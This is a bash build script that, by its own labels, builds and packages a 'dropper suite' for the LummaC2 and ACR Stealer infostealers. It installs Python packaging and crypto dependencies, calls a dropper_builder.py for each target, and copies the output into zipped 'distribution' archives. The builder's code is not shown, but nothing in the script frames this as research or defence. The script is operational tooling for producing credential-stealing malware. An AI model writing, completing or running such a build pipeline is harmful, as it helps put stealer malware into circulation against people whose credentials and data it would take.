#!/bin/bash
# ============================================================
# BUILD ALL DROPPERS - Batch Build Script
# ============================================================

set -e

echo "🔥 BUILDING DROPPER SUITE"
echo "=================================="

# Check dependencies
echo "[1/3] Checking dependencies..."
command -v python3 >/dev/null 2>&1 || { echo "❌ Python3 required"; exit 1; }

# Install dependencies
echo "[2/3] Installing dependencies..."
pip3 install cryptography pywin32 requests pycryptodome pyinstaller --quiet

# Build droppers
echo "[3/3] Building droppers..."

# Build Lumma dropper
echo ""
echo "[*] Building LummaC2 Dropper..."
python3 dropper_builder.py -t lumma -o droppers/lumma/

# Build ACR dropper
echo ""
echo "[*] Building ACR Stealer Dropper..."
python3 dropper_builder.py -t arc -o droppers/arc/

# Create distribution package
echo ""
echo "[*] Creating distribution package..."
mkdir -p dist/
cp droppers/lumma/lumma_builder.zip dist/lumma_builder.zip
cp droppers/arc/arc_builder.zip dist/arc_builder.zip

echo ""
echo "=================================="
echo "✅ BUILD COMPLETE"
echo "=================================="
echo "📁 Lumma Dropper: dist/lumma_builder.zip"
echo "📁 ACR Dropper: dist/arc_builder.zip"
echo ""
echo "📊 File Info:"
ls -lh dist/*.zip
echo "=================================="
